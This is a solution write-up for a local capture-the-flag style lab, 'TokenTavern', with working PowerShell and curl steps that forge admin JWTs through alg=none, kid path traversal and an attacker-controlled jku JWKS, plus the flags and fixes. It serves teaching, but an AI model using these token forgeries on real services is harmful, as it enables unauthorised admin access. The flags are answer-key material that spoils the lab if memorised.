# TokenTavern — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution tokentavern`.

Start with `bountylab start tokentavern` and open `http://127.0.0.1:18090`.
Log in first to get a real token:

```powershell
'{"email":"alice@test.local","password":"Alice#2026"}' | Set-Content -Encoding ascii t.json
$token = (curl.exe -s -X POST http://127.0.0.1:18090/api/login -H "Content-Type: application/json" --data-binary "@t.json" | ConvertFrom-Json).token
```

Tokens are `header.payload.signature`, each part base64url.

---

## 1. `alg-none` (critical, CWE-347, 400 points)

**Root cause:** `verifyLegacy()` returns the payload whenever
`header.alg === "none"` - unsigned tokens are accepted.

```powershell
$header = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('{"alg":"none","typ":"JWT"}')).TrimEnd('=').Replace('+','-').Replace('/','_')
$payload = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('{"sub":"x","role":"admin"}')).TrimEnd('=').Replace('+','-').Replace('/','_')
curl.exe -s "http://127.0.0.1:18090/api/admin/users?token=$header.$payload."
```

```
FLAG{4lg_n0n3_4cc3pt3d_4s_v4l1d}
```

**Fix:** pin the expected algorithm, require a signature.

---

## 2. `kid-traversal` (critical, CWE-22, 500 points)

**Root cause:** the `kid` header is joined onto `keys/` and the file's
content is used as the HMAC secret. `../../dev/null` is empty and readable,
so the secret is the empty string.

```powershell
$secret = [byte[]]@()  # /dev/null is empty
$header = b64('{"alg":"HS256","typ":"JWT","kid":"../../dev/null"}')
$payload = b64('{"sub":"x","role":"admin"}')
$sig = [Convert]::ToBase64String((New-Object System.Security.Cryptography.HMACSHA256 (,$secret)).ComputeHash([Text.Encoding]::UTF8.GetBytes("$header.$payload"))).TrimEnd('=').Replace('+','-').Replace('/','_')
curl.exe -s "http://127.0.0.1:18090/api/admin/audit?token=$header.$payload.$sig"
```

```
FLAG{k1d_p4th_tr4v3rs4l_s3l3cts_th3_k3y}
```

**Fix:** allow-list key ids (`kid === 'hs256.key'`), never treat them as paths.

---

## 3. `jku-trust` (critical, CWE-347, 600 points)

**Root cause:** `verifyJku()` fetches the JWKS from whatever URL the token's
`jku` header names, so the attacker supplies their own signing key.

1. Generate a keypair and upload the JWKS:

```powershell
$out = node -e "const c=require('crypto');const {publicKey,privateKey}=c.generateKeyPairSync('rsa',{modulusLength:2048});const jwk=publicKey.export({format:'jwk'});console.log(JSON.stringify({jwks:{keys:[{...jwk,kid:'evil-key'}]},private:privateKey.export({format:'pem',type:'pkcs8'}).toString()}))"
```

(`jwks` goes to `/api/uploads` as `{"name":"jwks.json","content":…}`, the
private key is used to sign.)

2. Sign an RS256 token with `jku` pointing at your uploaded JWKS **as seen
from inside the container** (the app listens on `8080` there - see
`docker-compose.yml`) and `kid` = `evil-key`:

```powershell
# jku = http://127.0.0.1:8080/uploads/jwks.json
curl.exe -s "http://127.0.0.1:18090/api/admin/billing?token=<forged>"
```

```
FLAG{jku_h34d3r_trusts_4tt4ck3r_jwks}
```

**Fix:** ignore `jku`/`x5u` from the token; use a fixed, trusted JWKS.

---

## Flags

Submit each with `bountylab submit tokentavern <flag>`.
